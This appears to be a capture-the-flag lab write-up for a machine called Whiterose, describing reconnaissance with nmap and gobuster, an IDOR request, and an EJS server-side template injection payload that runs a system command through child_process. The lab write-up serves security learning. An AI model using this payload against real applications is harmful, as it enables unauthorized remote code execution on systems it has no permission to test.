# Whiterose — Web Attack Chain (IDOR + SSTI)

[← Back to README](../../README.md)

**Category:** Web Application | **Status:** Completed

## Summary

Chained an Insecure Direct Object Reference (IDOR) with a Server-Side Template Injection (SSTI) vulnerability in an EJS-rendered application to achieve remote code execution.

## Attack Chain

1. **IDOR** — accessed unauthorized resources by manipulating object references
2. **EJS SSTI** — injected template syntax into an unsanitized input rendered server-side
3. **RCE** — leveraged the SSTI to execute arbitrary code

## Skills Demonstrated

Access control testing, template injection identification, exploit chaining.

## Methodology

### Reconnaissance

```bash
nmap -sC -sV -oA nmap/whiterose <target-ip>
```

Key findings:
- Web application on standard ports
- EJS templating engine identified
- API endpoints exposed

### Enumeration

```bash
# Directory enumeration
gobuster dir -u http://<target-ip> -w /usr/share/wordlists/dirb/common.txt -x php,html,js

# API discovery
curl http://<target-ip>/api/...
```

Findings:
- IDOR-vulnerable object references
- EJS template injection sink in user-controlled input
- No input sanitization on template rendering

### Exploitation

#### IDOR

```bash
# Manipulate object references
curl http://<target-ip>/api/resource/<other-user-id>
```

#### EJS SSTI

```bash
# Inject template syntax
POST /api/render
{"template":"<%= process.mainModule.require('child_process').exec('id') %>"}
```

Achieved remote code execution via chained IDOR → SSTI.

## Evidence & Artifacts

```
/home/kyle/security/engagements/web/whiterose/
├── nmap/
│   └── whiterose-ports
├── recon/
│   └── findings.md
└── notes.md
```

## Key Takeaways

- IDOR can expose internal objects and bypass authorization
- EJS SSTI requires unsafe user input in template rendering
- Chaining low-severity findings can lead to high-impact RCE

*Note: All flags and sensitive data have been redacted from this public report.*
